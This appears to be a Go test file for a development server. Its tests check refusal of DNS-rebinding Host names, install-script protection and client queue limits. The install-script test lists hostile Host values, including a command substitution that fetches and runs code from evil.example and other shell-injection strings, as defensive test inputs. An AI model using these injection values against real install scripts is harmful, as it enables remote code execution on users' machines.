package server

import (
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

// hosted sends a request to srv as if it had been made to another name: what a page does once
// the name it was loaded from points at this computer (DNS rebinding).
func hosted(t *testing.T, method, url, host string, header map[string]string, body string) (int, string) {
	t.Helper()
	req, _ := http.NewRequest(method, url, strings.NewReader(body))
	req.Host = host
	for k, v := range header {
		req.Header.Set(k, v)
	}
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	out, _ := io.ReadAll(resp.Body)
	return resp.StatusCode, string(out)
}

// The development server has no sign-in, so it answers only requests made to this computer's
// own name. A page on a name rebound to 127.0.0.1 sends matching Host and Origin headers; it is
// refused all the same, for reads, tickets and sockets as well as writes.
func TestDevModeRefusesOtherHostNames(t *testing.T) {
	srv := httptest.NewServer((&Server{Auth: DevAuth{}, Devices: &MemoryStore{}, AutoEnrol: true}).Handler())
	t.Cleanup(srv.Close)
	port := srv.URL[strings.LastIndex(srv.URL, ":"):]
	for _, host := range []string{"attacker.example" + port, "attacker.example", "127.0.0.1.attacker.example" + port, "localhost.attacker.example" + port, "192.168.1.10" + port} {
		with := map[string]string{"Content-Type": "application/json", "Origin": "http://" + host}
		for _, c := range []struct{ method, path, body string }{
			{"GET", "/api/v1/hosts", ""},
			{"POST", "/api/v1/ws-ticket", `{}`},
			{"PUT", "/api/v1/preferences", `{"quiet":false}`},
			{"GET", "/api/v1/clients/connect", ""},
			{"GET", "/api/v1/hosts/connect", ""},
		} {
			if code, _ := hosted(t, c.method, srv.URL+c.path, host, with, c.body); code != http.StatusForbidden {
				t.Errorf("%s %s as %q: %d, want 403", c.method, c.path, host, code)
			}
			// And with no Origin at all, as a rebound page's plain GET would arrive.
			if code, _ := hosted(t, c.method, srv.URL+c.path, host, map[string]string{"Content-Type": "application/json"}, c.body); code != http.StatusForbidden {
				t.Errorf("%s %s as %q with no Origin: %d, want 403", c.method, c.path, host, code)
			}
		}
	}
	for _, host := range []string{"127.0.0.1" + port, "localhost" + port, "LOCALHOST" + port, "[::1]" + port} {
		with := map[string]string{"Content-Type": "application/json", "Origin": "http://" + host}
		if code, _ := hosted(t, "GET", srv.URL+"/api/v1/hosts", host, with, ""); code != http.StatusOK {
			t.Errorf("hosts as %q: %d, want 200", host, code)
		}
	}
}

// Signed-in servers answer under whatever name they are deployed at: the check is the
// development server's alone.
func TestSignedInServerAnswersUnderItsOwnName(t *testing.T) {
	h := newHarness(t)
	req, _ := http.NewRequest("GET", h.srv.URL+"/api/v1/hosts", nil)
	req.Host = "outpost.example"
	req.Header.Set("Authorization", "Bearer web:alice")
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("hosts under a deployed name: %d", resp.StatusCode)
	}
}

// The install script names the server it came from, and people pipe it to a shell. A Host
// header that is more than a name or an address never reaches the script.
func TestInstallScriptRefusesAHostAShellWouldRun(t *testing.T) {
	srv := httptest.NewServer(Installer(t.TempDir()))
	t.Cleanup(srv.Close)
	for _, host := range []string{
		"x$(wget$IFS'evil.example';sh$IFS'index.html')",
		"x`id`", "x;id", `x"; id; "`, "x'y", "x$HOME", "x(y)", "-x", "x-",
	} {
		code, body := hosted(t, "GET", srv.URL+"/install.sh", host, nil, "")
		if code == http.StatusOK || strings.Contains(body, "SERVER=") {
			t.Errorf("Host %q: %d\n%s", host, code, body)
		}
	}
	for host, want := range map[string]string{
		"outpost.example":      `SERVER="https://outpost.example"`,
		"outpost.example:8443": `SERVER="https://outpost.example:8443"`,
		"127.0.0.1:8080":       `SERVER="http://127.0.0.1:8080"`,
		"localhost:8080":       `SERVER="http://localhost:8080"`,
		"[::1]:8080":           `SERVER="http://[::1]:8080"`,
		"10.0.0.5":             `SERVER="https://10.0.0.5"`,
	} {
		code, body := hosted(t, "GET", srv.URL+"/install.sh", host, nil, "")
		if code != http.StatusOK || !strings.Contains(body, want+"\n") {
			t.Errorf("Host %q: %d, want %s in\n%.200s", host, code, want, body)
		}
	}
}

// A client that reads nothing holds a bounded amount of the relay's memory: its queue is full
// by size long before it is full by count, and what was refused or written is no longer counted.
func TestAClientQueueIsBoundedBySize(t *testing.T) {
	c := &clientConn{out: make(chan []byte, clientQueue), done: make(chan struct{})}
	frame := make([]byte, frameLimit)
	taken := 0
	for c.enqueue(frame) {
		if taken++; taken > clientQueue {
			t.Fatal("the queue never filled")
		}
	}
	if got := int64(taken) * frameLimit; got > clientQueueBytes || got < clientQueueBytes-frameLimit {
		t.Fatalf("a silent client was sent %d bytes before its channel closed; the bound is %d", got, clientQueueBytes)
	}
	if c.queued.Load() != int64(taken)*frameLimit {
		t.Fatalf("a refused frame stayed counted: %d", c.queued.Load())
	}
	// Small frames still fill it by count.
	small := &clientConn{out: make(chan []byte, clientQueue), done: make(chan struct{})}
	n := 0
	for small.enqueue([]byte{1}) {
		n++
	}
	if n != clientQueue || small.queued.Load() != clientQueue {
		t.Fatalf("small frames: %d taken, %d bytes counted", n, small.queued.Load())
	}
	// A frame larger than the whole bound still goes to an empty queue rather than never.
	big := &clientConn{out: make(chan []byte, clientQueue), done: make(chan struct{})}
	if !big.enqueue(make([]byte, clientQueueBytes+1)) || big.enqueue([]byte{1}) {
		t.Fatal("an empty queue takes one frame of any size, and then no more")
	}
}
